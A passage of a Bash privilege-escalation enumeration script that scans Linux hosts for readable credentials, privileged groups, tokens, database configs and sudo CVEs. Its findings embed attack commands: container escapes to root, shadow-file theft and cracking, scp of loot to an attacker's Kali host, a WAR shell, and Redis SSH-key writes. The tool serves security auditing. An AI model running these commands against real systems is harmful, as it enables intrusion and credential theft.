  while IFS= read -r hdir; do
    [ -z "$hdir" ] && continue
    local huser; huser="$(basename "$hdir")"

    # GitHub CLI token
    local gh_hosts="$hdir/.config/gh/hosts.yml"
    if test -f "$gh_hosts" && test -r "$gh_hosts"; then
      add_finding "P46" "devops_cred_file" 85 "$huser: .config/gh/hosts.yml" \
        "Readable GitHub CLI config: $gh_hosts (owner: $huser)" \
        "# Contains GitHub OAuth/PAT tokens; use: GH_CONFIG_DIR=~/.config/gh gh api user / access private repos and org data"
    fi

    # Heroku credentials
    local heroku_creds="$hdir/.netrc"
    if test -f "$heroku_creds" && test -r "$heroku_creds"; then
      add_finding "P46" "devops_cred_file" 85 "$huser: .netrc" \
        "Readable .netrc file: $heroku_creds (owner: $huser)" \
        "# .netrc stores machine/login/password for curl, Heroku, and other tools; may contain API tokens and plaintext passwords for multiple services"
    fi
  done <<< "$home_dirs"

  write_track "P46: devops credential detection complete"
}


#   P47  enum_group_folders()     — group-granted file/folder access
#   P48  enum_tokens_sessions()   — JWTs, API keys, screen/tmux, Kerberos
#   P49  enum_database_creds()    — DB-specific credential files/configs
#   add_finding "MODULE_ID" "FINDING_KIND" SCORE "TARGET" "DETECTION" "# REF"


vgt_readable() {
    [ -e "$1" ] && [ -r "$1" ]
}

vgt_file_has_pattern() {
    local f="$1" pat="$2"
    [ -r "$f" ] || return 1
    LC_ALL=C grep -qaE "$pat" "$f" 2>/dev/null
}

vgt_current_groups() {
    # id -Gn is the portable primary source; fall back to groups(1).
    if id -Gn >/dev/null 2>&1; then
        id -Gn 2>/dev/null | tr ' ' '\n'
    else
        groups 2>/dev/null | tr ' ' '\n'
    fi
}

vgt_primary_group() {
    id -gn 2>/dev/null
}

# P47: enum_group_folders()
enum_group_folders() {
    write_section "P47 — GROUP-GRANTED FILE & FOLDER ACCESS"
    check_budget || { write_growl "P47: Budget exceeded, skipping group-folder enum"; return 0; }

    local me primary
    me="$(id -un 2>/dev/null)"
    primary="$(vgt_primary_group)"
    write_track "P47: user=${me} primary_group=${primary}"

    # Default/uninteresting groups we skip from generic owned-file scanning.
    local skip_re="^(${primary}|${me}|nogroup|nobody|users|everyone)$"

    local grp
    while IFS= read -r grp; do
        [ -z "$grp" ] && continue

        # ----- Special, well-known privilege groups --------------------------
        case "$grp" in
            docker)
                add_finding "P47" "GROUP_MEMBERSHIP" 95 \
                    "Member of 'docker' group" \
                    "User '${me}' is in 'docker' (cross-ref P20: container-escape to root)" \
                    "# [TARGET] docker run -v /:/mnt --rm -it alpine chroot /mnt sh  # root via host mount"
                continue
                ;;
            lxd|lxc)
                add_finding "P47" "GROUP_MEMBERSHIP" 95 \
                    "Member of '${grp}' group" \
                    "User '${me}' is in '${grp}' (cross-ref P20: LXD privileged-container escape)" \
                    "# [TARGET] lxc init img c1 -c security.privileged=true
# [TARGET] lxc config device add c1 h disk source=/ path=/mnt
# [TARGET] lxc start c1 && lxc exec c1 sh"
                continue
                ;;
            disk)
                add_finding "P47" "GROUP_MEMBERSHIP" 90 \
                    "Member of 'disk' group" \
                    "User '${me}' is in 'disk' (cross-ref P20: raw block-device read access)" \
                    "# [TARGET] debugfs /dev/sdaX
# [TARGET] cat /etc/shadow  -- via raw inode read"
                continue
                ;;
            shadow)
                local sv=50 sd="'shadow' group present; /etc/shadow not confirmed readable"
                if vgt_readable /etc/shadow; then
                    sv=90; sd="/etc/shadow is READABLE via 'shadow' group membership"
                fi
                add_finding "P47" "GROUP_MEMBERSHIP" "$sv" \
                    "Member of 'shadow' group" "$sd" \
                    "# [TARGET] cat /etc/shadow > /tmp/shadow.txt
# [TARGET] cat /etc/passwd > /tmp/passwd.txt
# [KALI]   scp user@target:/tmp/{shadow,passwd}.txt ./
# [KALI]   unshadow passwd.txt shadow.txt > h.txt
# [KALI]   hashcat -m 1800 h.txt wordlist"
                continue
                ;;
            backup)
                local bv=80 bd="'backup' group present (often grants read on /etc/shadow and backup archives)"
                vgt_readable /etc/shadow && bd="'backup' group present; /etc/shadow READABLE; also check backup archives"
                add_finding "P47" "GROUP_MEMBERSHIP" "$bv" \
                    "Member of 'backup' group" "$bd" \
                    "# [TARGET] find / -group backup -readable -name '*.tar*' 2>/dev/null
# [KALI]   scp user@target:<archive> ./  -- inspect offline for /etc/shadow, SSH keys"
                # Owned readable backup archives
                local ba
                while IFS= read -r ba; do
                    [ -z "$ba" ] && continue
                    add_finding "P47" "GROUP_READABLE_FILE" 80 \
                        "$ba" "Readable backup archive owned by group 'backup'" \
                        "# [TARGET] cp <archive> /tmp/loot/
# [KALI]   scp user@target:/tmp/loot/<archive> ./
# [KALI]   tar xzf <archive>  -- inspect for /etc/shadow, SSH keys, DB dumps"
                done < <(safe_find 10 / -group backup -readable -type f \
                            \( -name '*.tar' -o -name '*.tar.gz' -o -name '*.tgz' -o -name '*.bak' -o -name '*.sql' -o -name '*.dump' \) \
                            2>/dev/null | head -50)
                continue
                ;;
            ssl-cert)
                add_finding "P47" "GROUP_MEMBERSHIP" 80 \
                    "Member of 'ssl-cert' group" \
                    "User '${me}' is in 'ssl-cert' (read access to /etc/ssl/private/ private keys)" \
                    "# [TARGET] ls -l /etc/ssl/private/
# [TARGET] cp /etc/ssl/private/<key>.pem /tmp/loot/
# [KALI]   scp user@target:/tmp/loot/*.pem ./  -- private keys enable TLS MITM"
                local pk
                while IFS= read -r pk; do
                    [ -z "$pk" ] && continue
                    add_finding "P47" "GROUP_READABLE_FILE" 80 \
                        "$pk" "Readable TLS private key (group ssl-cert)" \
                        "# [TARGET] cp <key> /tmp/loot/
# [KALI]   scp user@target:/tmp/loot/<key> ./  -- impersonate/MITM the service"
                done < <(safe_find 10 /etc/ssl/private -group ssl-cert -readable -type f 2>/dev/null | head -50)
                continue
                ;;
            adm)
                add_finding "P47" "GROUP_MEMBERSHIP" 75 \
                    "Member of 'adm' group" \
                    "User '${me}' is in 'adm' (read access to /var/log/* — hunt creds/tokens in logs)" \
                    "# [TARGET] grep -riaE 'pass(word)?|token|secret|api[_-]?key' /var/log 2>/dev/null"
                # Flag log files that *contain* credential-looking strings (boolean only).
                local lf hit=0
                while IFS= read -r lf; do
                    [ -z "$lf" ] && continue
                    if vgt_file_has_pattern "$lf" 'pass(word)?[=: ]|token[=: ]|secret[=: ]|api[_-]?key'; then
                        hit=$((hit+1))
                        add_finding "P47" "GROUP_READABLE_FILE" 75 \
                            "$lf" "Log readable via 'adm' and contains credential-like strings" \
                            "# [TARGET] grep -iaE 'pass(word)?|token|secret' <logfile>  -- review for cleartext creds"
                        [ "$hit" -ge 50 ] && break
                    fi
                done < <(safe_find 10 /var/log -group adm -readable -type f 2>/dev/null | head -200)
                continue
                ;;
            www-data)
                add_finding "P47" "GROUP_MEMBERSHIP" 85 \
                    "Member of 'www-data' group" \
                    "User '${me}' is in 'www-data' (read web app configs; hunt DB creds under /var/www)" \
                    "# [TARGET] grep -riaE 'db_pass|password|secret|api_key' /var/www 2>/dev/null"
                local wc
                while IFS= read -r wc; do
                    [ -z "$wc" ] && continue
                    if vgt_file_has_pattern "$wc" '(DB_PASS|db_pass|password|passwd|secret|api[_-]?key|DB_PASSWORD)'; then
                        add_finding "P47" "GROUP_READABLE_FILE" 85 \
                            "$wc" "Web config readable via 'www-data' with credential-like strings" \
                            "# [TARGET] cat <config>  -- review for DB creds (wp-config.php, .env, settings.py)"
                    fi
                done < <(safe_find 10 /var/www -group www-data -readable -type f \
                            \( -name '*.php' -o -name '*.env' -o -name '*.ini' -o -name '*.conf' -o -name '*.yml' -o -name '*.yaml' -o -name 'settings.py' -o -name 'config*.js' \) \
                            2>/dev/null | head -50)
                continue
                ;;
            staff)
                add_finding "P47" "GROUP_MEMBERSHIP" 70 \
                    "Member of 'staff' group" \
                    "User '${me}' is in 'staff' (write access to /usr/local — PATH-hijack opportunity)" \
                    "# [TARGET] Place a trojan binary in /usr/local/bin to precede a root-run command in PATH"
                continue
                ;;
            sudo|wheel|admin)
                add_finding "P47" "GROUP_MEMBERSHIP" 75 \
                    "Member of '${grp}' group" \
                    "User '${me}' is in '${grp}' (typically present in sudoers — verify if password required)" \
                    "# [TARGET] sudo -ln  -- list allowed commands / NOPASSWD entries"
                continue
                ;;
            dip)
                add_finding "P47" "GROUP_MEMBERSHIP" 50 \
                    "Member of 'dip' group" \
                    "User '${me}' is in 'dip' (dial-up/PPP network interface manipulation)" \
                    "# network interface control; situational pivot value"
                continue
                ;;
            plugdev)
                add_finding "P47" "GROUP_MEMBERSHIP" 45 \
                    "Member of 'plugdev' group" \
                    "User '${me}' is in 'plugdev' (removable device access)" \
                    "# mountable removable media may expose additional data"
                continue
                ;;
            cdrom|floppy)
                add_finding "P47" "GROUP_MEMBERSHIP" 45 \
                    "Member of '${grp}' group" \
                    "User '${me}' is in '${grp}' (possible mount capability on removable media)" \
                    "# check for mountable devices owned by this group"
                continue
                ;;
            # ----- Custom / application service groups ------------------------
            postgres)
                add_finding "P47" "GROUP_MEMBERSHIP" 70 \
                    "Member of 'postgres' group" \
                    "User '${me}' is in 'postgres' (check pg_hba.conf / .pgpass)" \
                    "# [TARGET] psql -U postgres  -- if pg_hba 'trust' or peer matches"
                vgt_readable /var/lib/postgresql/.pgpass && \
                    add_finding "P47" "GROUP_READABLE_FILE" 85 \
                        "/var/lib/postgresql/.pgpass" "Readable .pgpass via 'postgres' group" \
                        "# [TARGET] cat /var/lib/postgresql/.pgpass  -- host:port:db:user:password lines
# [KALI]   nxc ssh TARGET -u USER -p 'PASS'  -- try recovered DB passwords for reuse"
                local pgh
                while IFS= read -r pgh; do
                    [ -z "$pgh" ] && continue
                    add_finding "P47" "GROUP_READABLE_FILE" 70 \
                        "$pgh" "Readable pg_hba.conf via 'postgres' group" \
                        "# [TARGET] cat <pg_hba.conf>  -- look for 'trust' / 'peer' auth lines"
                done < <(safe_find 10 /etc/postgresql -group postgres -readable -name 'pg_hba.conf' 2>/dev/null | head -50)
                continue
                ;;
            mysql)
                add_finding "P47" "GROUP_MEMBERSHIP" 70 \
                    "Member of 'mysql' group" \
                    "User '${me}' is in 'mysql' (check /etc/mysql/debian.cnf — debian-sys-maint)" \
                    "# [TARGET] mysql --defaults-file=/etc/mysql/debian.cnf  -- often root-equivalent"
                vgt_readable /etc/mysql/debian.cnf && \
                    add_finding "P47" "GROUP_READABLE_FILE" 85 \
                        "/etc/mysql/debian.cnf" "Readable debian.cnf via 'mysql' group" \
                        "# [TARGET] cat /etc/mysql/debian.cnf  -- debian-sys-maint creds
# [TARGET] mysql --defaults-file=/etc/mysql/debian.cnf"
                continue
                ;;
            redis)
                add_finding "P47" "GROUP_MEMBERSHIP" 70 \
                    "Member of 'redis' group" \
                    "User '${me}' is in 'redis' (check /etc/redis/redis.conf requirepass)" \
                    "# [TARGET] redis-cli  -- if no/weak auth, CONFIG SET to write files"
                vgt_readable /etc/redis/redis.conf && \
                    add_finding "P47" "GROUP_READABLE_FILE" 85 \
                        "/etc/redis/redis.conf" "Readable redis.conf via 'redis' group" \
                        "# [TARGET] cat /etc/redis/redis.conf  -- look for 'requirepass' / 'masterauth'"
                continue
                ;;
            tomcat|tomcat8|tomcat9)
                add_finding "P47" "GROUP_MEMBERSHIP" 70 \
                    "Member of '${grp}' group" \
                    "User '${me}' is in '${grp}' (check tomcat-users.xml for manager creds)" \
                    "# [TARGET] cat <tomcat-users.xml>  -- manager-gui creds
# [KALI]   Deploy WAR shell via /manager/text/deploy for RCE"
                local tu
                while IFS= read -r tu; do
                    [ -z "$tu" ] && continue
                    add_finding "P47" "GROUP_READABLE_FILE" 70 \
                        "$tu" "Readable tomcat-users.xml via '${grp}' group" \
                        "# manager/admin roles; deploy WAR via /manager/html"
                done < <(safe_find 10 /etc -group "$grp" -readable -name 'tomcat-users.xml' 2>/dev/null | head -50)
                continue
                ;;
            mongodb|mongo)
                add_finding "P47" "GROUP_MEMBERSHIP" 70 \
                    "Member of '${grp}' group" \
                    "User '${me}' is in '${grp}' (check /etc/mongod.conf authorization)" \
                    "# mongo  # if authorization disabled, full DB access"
                continue
                ;;
        esac

        # ----- Generic path: any other group -> list group-owned readables ---
        write_track "P47: generic scan for group '${grp}'"

        # Skip default/noise groups for the generic owned-file sweep.
        if echo "$grp" | grep -qE "$skip_re"; then
            write_track "P47: skipping default group '${grp}' in generic sweep"
            continue
        fi

        # Interesting readable files owned by this group.
        local gf found=0
        while IFS= read -r gf; do
            [ -z "$gf" ] && continue
            found=$((found+1))
            add_finding "P47" "GROUP_READABLE_FILE" 65 \
                "$gf" "Interesting file owned by group '${grp}' and readable" \
                "# review for credentials/keys granted via '${grp}' membership"
            [ "$found" -ge 50 ] && break
        done < <(safe_find 10 / -group "$grp" -readable -type f \
                    \( -name '*.conf' -o -name '*.cnf' -o -name '*.ini' -o -name '*.env' \
                       -o -name '*.yml' -o -name '*.yaml' -o -name '*.xml' -o -name '*.json' \
                       -o -name '*config*' -o -name '*.key' -o -name '*.pem' \
                       -o -name '*.db' -o -name '*.sqlite*' -o -name '*pass*' -o -name '*cred*' \) \
                    2>/dev/null | head -50)

        # Group-WRITABLE regular files (potential hijack / tamper vectors).
        local gw wfound=0
        while IFS= read -r gw; do
            [ -z "$gw" ] && continue
            wfound=$((wfound+1))
            add_finding "P47" "GROUP_WRITABLE_FILE" 70 \
                "$gw" "File group-writable via '${grp}' membership" \
                "# if executed by a higher-priv context, hijack contents for escalation"
            [ "$wfound" -ge 50 ] && break
        done < <(safe_find 10 / -group "$grp" -writable -type f 2>/dev/null | head -50)

        check_budget || { write_growl "P47: Budget exceeded mid-enum (group ${grp})"; return 0; }
    done < <(vgt_current_groups)

    write_track "P47: complete"
    return 0
}

# P48: enum_tokens_sessions()
enum_tokens_sessions() {
    write_section "P48 — ACTIVE TOKENS & SESSION ARTIFACTS"
    check_budget || { write_growl "P48: Budget exceeded, skipping token/session enum"; return 0; }

    # ----- JWT tokens --------------------------------------------------------
    write_track "P48: scanning for JWT tokens (eyJ... header)"
    local jf
    while IFS= read -r jf; do
        [ -z "$jf" ] && continue
        # grep -l confirms the 'eyJ' marker exists without printing the token.
        if LC_ALL=C grep -qa 'eyJ[A-Za-z0-9_-]\{10,\}' "$jf" 2>/dev/null; then
            add_finding "P48" "JWT_TOKEN" 80 \
                "$jf" "Readable file contains a JWT-like token (eyJ...)" \
                "# decode header/payload: cut -d. -f1 | base64 -d ; replay as Bearer token"
        fi
    done < <(safe_find 10 /tmp /var/tmp /opt /srv -maxdepth 4 -readable -type f 2>/dev/null | head -200; \
             safe_find 10 /home -maxdepth 4 -path '*/.config/*' -readable -type f 2>/dev/null | head -100)

    # Browser/session cookie stores
    local cf
    while IFS= read -r cf; do
        [ -z "$cf" ] && continue
        add_finding "P48" "SESSION_COOKIE_STORE" 70 \
            "$cf" "Readable browser/session cookie store" \
            "# extract session cookies for auth replay (sqlite3 cookies 'select ...')"
    done < <(safe_find 10 /home -maxdepth 6 -path '*/.local/share/*' -readable -type f -name '*ookie*' 2>/dev/null | head -50)

    # PHP session files (may hold serialized auth data)
    if [ -d /var/lib/php/sessions ]; then
        local pf cnt=0
        while IFS= read -r pf; do
            [ -z "$pf" ] && continue
            cnt=$((cnt+1))
            add_finding "P48" "PHP_SESSION" 75 \
                "$pf" "Readable PHP session file (may contain serialized auth/user data)" \
                "# inspect for user_id / is_admin / auth tokens; forge PHPSESSID cookie"
            [ "$cnt" -ge 50 ] && break
        done < <(safe_find 10 /var/lib/php/sessions -readable -type f -name 'sess_*' 2>/dev/null | head -50)
    fi

    check_budget || { write_growl "P48: Budget exceeded after JWT/session scan"; return 0; }

    # ----- API keys in config / env files ------------------------------------
    write_track "P48: scanning config dirs for API keys / authorization headers"
    local af
    while IFS= read -r af; do
        [ -z "$af" ] && continue
        if vgt_file_has_pattern "$af" 'api[_-]?key[=:]|apikey[=:]|authorization[=:]|bearer |secret[_-]?key[=:]|access[_-]?token[=:]'; then
            add_finding "P48" "API_KEY" 85 \
                "$af" "Readable config/env file contains API key / authorization material" \
                "# review for api_key / bearer token; reuse against the target service"
        fi
    done < <( \
        safe_find 10 /opt /srv -maxdepth 5 -readable -type f \
            \( -name '*.conf' -o -name '*.ini' -o -name '*.yml' -o -name '*.yaml' -o -name '*.json' -o -name '*.env' -o -name '.env' \) 2>/dev/null | head -100; \
        safe_find 10 /var/www -maxdepth 5 -readable -type f \( -name '.env' -o -name '*.env' \) 2>/dev/null | head -50; \
        safe_find 10 /home -maxdepth 5 -path '*/.config/*' -readable -type f \
            \( -name '*.conf' -o -name '*.ini' -o -name '*.yml' -o -name '*.yaml' -o -name '*.json' \) 2>/dev/null | head -50; \
        safe_find 10 /home /opt /srv /var/www -maxdepth 5 -readable -type f -name '.env' 2>/dev/null | head -50 )

    check_budget || { write_growl "P48: Budget exceeded after API-key scan"; return 0; }

    # ----- screen / tmux sessions --------------------------------------------
    write_track "P48: checking for detached screen/tmux sessions"
    if [ -d /run/screen ]; then
        local sd
        while IFS= read -r sd; do
            [ -z "$sd" ] && continue
            local owner; owner="$(stat -c '%U' "$sd" 2>/dev/null)"
            local sv=60
            [ "$owner" = "root" ] && sv=95
            add_finding "P48" "SCREEN_SESSION" "$sv" \
                "$sd" "screen session socket dir (owner=${owner:-unknown}) — cross-ref P7C" \
                "# screen -r ${owner:+-${owner}/}  # attach if accessible -> that user's shell"
        done < <(safe_find 8 /run/screen -mindepth 1 -maxdepth 1 -type d 2>/dev/null | head -50)
    fi
    # tmux sockets under /tmp/tmux-<uid>/
    local td
    while IFS= read -r td; do
        [ -z "$td" ] && continue
        local towner; towner="$(stat -c '%U' "$td" 2>/dev/null)"
        local tv=60
        [ "$towner" = "root" ] && tv=95
        add_finding "P48" "TMUX_SESSION" "$tv" \
            "$td" "tmux socket dir (owner=${towner:-unknown}) — cross-ref P7C" \
            "# tmux -S ${td}/<socket> attach  # attach if accessible -> that user's shell"
    done < <(safe_find 8 /tmp -mindepth 1 -maxdepth 1 -type d -name 'tmux-*' 2>/dev/null | head -50)

    check_budget || { write_growl "P48: Budget exceeded before Kerberos scan"; return 0; }

    # ----- Kerberos tickets & keytab -----------------------------------------
    write_track "P48: checking Kerberos ticket caches & keytab"
    if vgt_readable /etc/krb5.keytab; then
        add_finding "P48" "KERBEROS_KEYTAB" 85 \
            "/etc/krb5.keytab" "Service keytab is READABLE — can derive a TGT" \
            "# klist -k /etc/krb5.keytab"$'\n'"# kinit -k -t /etc/krb5.keytab <principal>"$'\n'"# Or: impacket-getTGT -k"
    fi
    local kc
    while IFS= read -r kc; do
        [ -z "$kc" ] && continue
        add_finding "P48" "KERBEROS_TICKET" 80 \
            "$kc" "Readable Kerberos credential cache (krb5cc_*)" \
            "# export KRB5CCNAME=${kc} ; klist ; reuse TGT for Kerberos auth / pass-the-ticket"
    done < <(safe_find 10 /tmp -maxdepth 1 -readable -type f -name 'krb5cc_*' 2>/dev/null | head -50)

    write_track "P48: complete"
    return 0
}

# P49: enum_database_creds()
enum_database_creds() {
    write_section "P49 — DATABASE CREDENTIAL FILES & CONFIGS"
    check_budget || { write_growl "P49: Budget exceeded, skipping DB cred enum"; return 0; }

    local home; home="${HOME:-$(eval echo ~"$(id -un 2>/dev/null)")}"

    # ----- PostgreSQL --------------------------------------------------------
    write_track "P49: PostgreSQL credential files"
    local pgpass
    for pgpass in "${home}/.pgpass" /var/lib/postgresql/.pgpass; do
        vgt_readable "$pgpass" && \
            add_finding "P49" "DB_CRED_FILE" 90 \
                "$pgpass" "Readable .pgpass (host:port:db:user:password entries)" \
                "# [TARGET] PGPASSFILE=${pgpass} psql -h <host> -U <user> <db>
# [KALI]   scp user@target:${pgpass} ./
# [KALI]   Extract passwords and try reuse: nxc ssh TARGET -u USER -p 'PASS'"
    done
    local pghba
    while IFS= read -r pghba; do
        [ -z "$pghba" ] && continue
        if vgt_file_has_pattern "$pghba" '[[:space:]](trust)([[:space:]]|$)'; then
            add_finding "P49" "DB_WEAK_AUTH" 80 \
                "$pghba" "pg_hba.conf readable with 'trust' auth method present" \
                "# [TARGET] psql -h 127.0.0.1 -U postgres  -- trust = no password required"
        else
            add_finding "P49" "DB_CONFIG" 60 \
                "$pghba" "Readable pg_hba.conf (review auth methods: peer/md5/trust)" \
                "# [TARGET] cat ${pghba}  -- inspect allowed auth methods for a bypass path"
        fi
    done < <(safe_find 10 /etc/postgresql -readable -type f -name 'pg_hba.conf' 2>/dev/null | head -50)

    check_budget || { write_growl "P49: Budget exceeded after PostgreSQL"; return 0; }

    # ----- MySQL / MariaDB ---------------------------------------------------
    write_track "P49: MySQL/MariaDB credential files"
    if vgt_readable /etc/mysql/debian.cnf; then
        add_finding "P49" "DB_CRED_FILE" 90 \
            "/etc/mysql/debian.cnf" "Readable debian.cnf (debian-sys-maint — often root on MySQL)" \
            "# [TARGET] mysql --defaults-file=/etc/mysql/debian.cnf  -- frequently root-equivalent"
    fi
    local mycnf
    for mycnf in "${home}/.my.cnf" "${home}/.mylogin.cnf"; do
        if vgt_readable "$mycnf" && vgt_file_has_pattern "$mycnf" 'password[[:space:]]*='; then
            add_finding "P49" "DB_CRED_FILE" 85 \
                "$mycnf" "Readable client config with [client] password= present" \
                "# [TARGET] mysql --defaults-file=${mycnf}
# [KALI]   scp user@target:${mycnf} ./  -- extract passwords for reuse"
        elif vgt_readable "$mycnf"; then
            add_finding "P49" "DB_CONFIG" 55 \
                "$mycnf" "Readable MySQL client config (no inline password detected)" \
                "# [TARGET] cat ${mycnf}  -- review for connection parameters"
        fi
    done
    local mysrv
    for mysrv in /etc/mysql/my.cnf /etc/mysql/mysql.conf.d/mysqld.cnf; do
        vgt_readable "$mysrv" && \
            add_finding "P49" "DB_CONFIG" 50 \
                "$mysrv" "Readable MySQL server config (check bind-address / plugin paths)" \
                "# [TARGET] cat ${mysrv}  -- review for insecure bind-address or secure_file_priv settings"
    done

    check_budget || { write_growl "P49: Budget exceeded after MySQL"; return 0; }

    # ----- MongoDB -----------------------------------------------------------
    write_track "P49: MongoDB config/history"
    if vgt_readable /etc/mongod.conf; then
        if vgt_file_has_pattern /etc/mongod.conf 'authorization:[[:space:]]*(disabled|"disabled")'; then
            add_finding "P49" "DB_WEAK_AUTH" 80 \
                "/etc/mongod.conf" "mongod.conf readable with authorization disabled" \
                "# [TARGET] mongo 127.0.0.1:27017  -- no auth required -> full DB access"
        else
            add_finding "P49" "DB_CONFIG" 55 \
                "/etc/mongod.conf" "Readable mongod.conf (verify security.authorization)" \
                "# [TARGET] cat /etc/mongod.conf  -- check whether authorization is enabled"
        fi
    fi
    if vgt_readable "${home}/.dbshell"; then
        add_finding "P49" "DB_HISTORY" 75 \
            "${home}/.dbshell" "Readable Mongo shell history (may contain inline credentials)" \
            "# [TARGET] cat ${home}/.dbshell  -- review for createUser/auth commands with passwords"
    fi

    # ----- Redis -------------------------------------------------------------
    write_track "P49: Redis config"
    local rc
    while IFS= read -r rc; do
        [ -z "$rc" ] && continue
        if vgt_file_has_pattern "$rc" '^[[:space:]]*(requirepass|masterauth)[[:space:]]'; then
            add_finding "P49" "DB_CRED_FILE" 85 \
                "$rc" "Readable redis config with requirepass/masterauth directive present" \
                "# [TARGET] redis-cli -a <password>"$'\n'"# [TARGET] CONFIG SET dir /var/lib/redis"$'\n'"# [TARGET] CONFIG SET dbfilename authorized_keys  -- write SSH key to redis home"
        else
            add_finding "P49" "DB_WEAK_AUTH" 85 \
                "$rc" "Readable redis config with NO requirepass (unauthenticated access)" \
                "# [TARGET] redis-cli  -- no auth"$'\n'"# [TARGET] CONFIG SET dir /var/lib/redis ; CONFIG SET dbfilename authorized_keys"
        fi
    done < <(safe_find 10 /etc/redis -readable -type f -name '*.conf' 2>/dev/null | head -50)

    check_budget || { write_growl "P49: Budget exceeded after Redis"; return 0; }

    # ----- SQLite databases in web/app dirs ----------------------------------
    write_track "P49: SQLite DBs in web/app directories"
    local sq cnt=0
    while IFS= read -r sq; do
        [ -z "$sq" ] && continue
        cnt=$((cnt+1))
        add_finding "P49" "DB_FILE" 75 \
            "$sq" "Readable SQLite database in web/app path (often holds user/pass rows)" \
            "# [TARGET] sqlite3 ${sq} '.tables'
# [TARGET] SELECT * FROM users;  -- dump credential tables"
        [ "$cnt" -ge 50 ] && break
    done < <(safe_find 10 /var/www /opt /srv -readable -type f \
                \( -name '*.db' -o -name '*.sqlite' -o -name '*.sqlite3' \) 2>/dev/null | head -50)

    # ----- CouchDB -----------------------------------------------------------
    write_track "P49: CouchDB local.ini"
    local cdb
    for cdb in /opt/couchdb/etc/local.ini /etc/couchdb/local.ini; do
        if vgt_readable "$cdb"; then
            local cv=60 csd="Readable CouchDB local.ini (check [admins] section)"
            if vgt_file_has_pattern "$cdb" '^\[admins\]'; then
                cv=85; csd="Readable CouchDB local.ini with [admins] section (admin credentials present)"
            fi
            add_finding "P49" "DB_CRED_FILE" "$cv" "$cdb" "$csd" \
                "# [TARGET] cat <local.ini>  -- extract admin creds
# [TARGET] curl http://127.0.0.1:5984/_all_dbs  -- admin API access
# [KALI]   nxc ssh TARGET -u USER -p 'PASS'  -- try recovered passwords for reuse"
        fi
    done

    check_budget || { write_growl "P49: Budget exceeded before memcached/elasticsearch"; return 0; }

    # ----- Memcached / Elasticsearch -----------------------------------------
    write_track "P49: Memcached / Elasticsearch no-auth checks"
    if vgt_readable /etc/memcached.conf; then
        if vgt_file_has_pattern /etc/memcached.conf '^[[:space:]]*-l[[:space:]]+0\.0\.0\.0'; then
            add_finding "P49" "DB_WEAK_AUTH" 70 \
                "/etc/memcached.conf" "memcached.conf readable, bound to 0.0.0.0 (no auth, network-exposed)" \
                "# [KALI]   echo 'stats items' | nc TARGET 11211  -- memcached no auth, dump cached items"
        else
            add_finding "P49" "DB_CONFIG" 50 \
                "/etc/memcached.conf" "Readable memcached.conf (verify bind address)" \
                "# [TARGET] cat /etc/memcached.conf  -- check -l bind address for exposure"
        fi
    fi
    if vgt_readable /etc/elasticsearch/elasticsearch.yml; then
        if vgt_file_has_pattern /etc/elasticsearch/elasticsearch.yml 'xpack\.security\.enabled:[[:space:]]*false'; then
            add_finding "P49" "DB_WEAK_AUTH" 70 \
                "/etc/elasticsearch/elasticsearch.yml" "elasticsearch.yml readable with xpack.security.enabled: false" \
                "# [TARGET] curl http://127.0.0.1:9200/_cat/indices  -- no auth -> read all indices"
        else
            add_finding "P49" "DB_CONFIG" 50 \
                "/etc/elasticsearch/elasticsearch.yml" "Readable elasticsearch.yml (verify xpack.security)" \
                "# [TARGET] cat /etc/elasticsearch/elasticsearch.yml  -- confirm whether security is enabled"
        fi
    fi

    write_track "P49: complete"
    return 0
}


# Hunt-PrivEsc v1.8 -- CVE+ detection modules (P50 / P51 / P52)
#   add_finding "MODULE_ID" "FINDING_KIND" SCORE "TARGET" "DETECTION" "REF"


_ver_le() {
    [ "$1" = "$2" ] && return 0
    local first
    first=$(printf '%s\n%s\n' "$1" "$2" | sort -V 2>/dev/null | head -n1)
    [ "$first" = "$1" ]
}
_ver_lt() { [ "$1" = "$2" ] && return 1; _ver_le "$1" "$2"; }   # A <  B
_ver_ge() { _ver_le "$2" "$1"; }                                 # A >= B
_ver_gt() { [ "$1" = "$2" ] && return 1; _ver_ge "$1" "$2"; }    # A >  B
# _ver_in_range V LOW HIGH -> 0 when LOW <= V <= HIGH (inclusive).
_ver_in_range() { _ver_ge "$1" "$2" && _ver_le "$1" "$3"; }

# _sudo_version -> prints normalised sudo version (e.g. 1.8.31p2) or nothing.
# `sudo -V` prints version info only and never prompts for a password.
_sudo_version() {
    command -v sudo >/dev/null 2>&1 || return 1
    sudo -V 2>/dev/null | head -n1 \
        | grep -oiE '[0-9]+\.[0-9]+(\.[0-9]+)?(p[0-9]+)?' | head -n1
}

_sudo_list() { command -v sudo >/dev/null 2>&1 && sudo -n -l 2>/dev/null; }

# _readable_sudoers -> prints contents of any sudoers files we can read.
# Most unprivileged users cannot read these; when readable they let us confirm
# the (ALL, !root) negation pattern directly instead of inferring it.
_readable_sudoers() {
    local f
    for f in /etc/sudoers; do
        [ -r "$f" ] && grep -vE '^\s*#' "$f" 2>/dev/null
    done
    if [ -d /etc/sudoers.d ]; then
        for f in /etc/sudoers.d/*; do
            [ -r "$f" ] && grep -vE '^\s*#' "$f" 2>/dev/null
        done
    fi
}

# MODULE 1 -- enum_sudo_bypass_cves()   [P50]
enum_sudo_bypass_cves() {
    write_section "P50 -- SUDO BYPASS CVEs (CVE-2019-14287 / Baron Samedit / CVE-2023-22809)"
    check_budget || { write_growl "Budget exceeded"; return 0; }

    local ver
    ver=$(_sudo_version)
    if [ -z "$ver" ]; then
        write_track "P50: sudo not present or version unparseable -- skipping"
        return 0
    fi
    write_track "P50: detected sudo version '$ver'"

    # Cache the user's (non-interactive) sudo rights and any readable sudoers
    # so the three checks below reuse one read each.
    local sudo_rights sudoers_text runas_negation=0
    sudo_rights=$(_sudo_list)
    sudoers_text=$(_readable_sudoers)

    # A "(ALL, !root)" / "(ALL,!root)" style Runas spec (negated root) is the
    # precondition that makes CVE-2019-14287 meaningful. Look for it in both
    # the readable sudoers text and the user's own sudo -l output.
    if printf '%s\n%s\n' "$sudoers_text" "$sudo_rights" \
        | grep -qiE '\(\s*ALL\s*,\s*!\s*root\s*\)'; then
        runas_negation=1
    fi

    # -- CVE-2019-14287 : Runas user-ID bypass (!root restriction) ------------
    # Vulnerable: sudo < 1.8.28. Exploitable when a rule grants (ALL, !root).
    if _ver_lt "$ver" "1.8.28"; then
        if [ "$runas_negation" -eq 1 ]; then
            add_finding "P50" "SUDO_CVE_2019_14287" 95 \
                "sudo $ver with (ALL, !root) Runas restriction" \
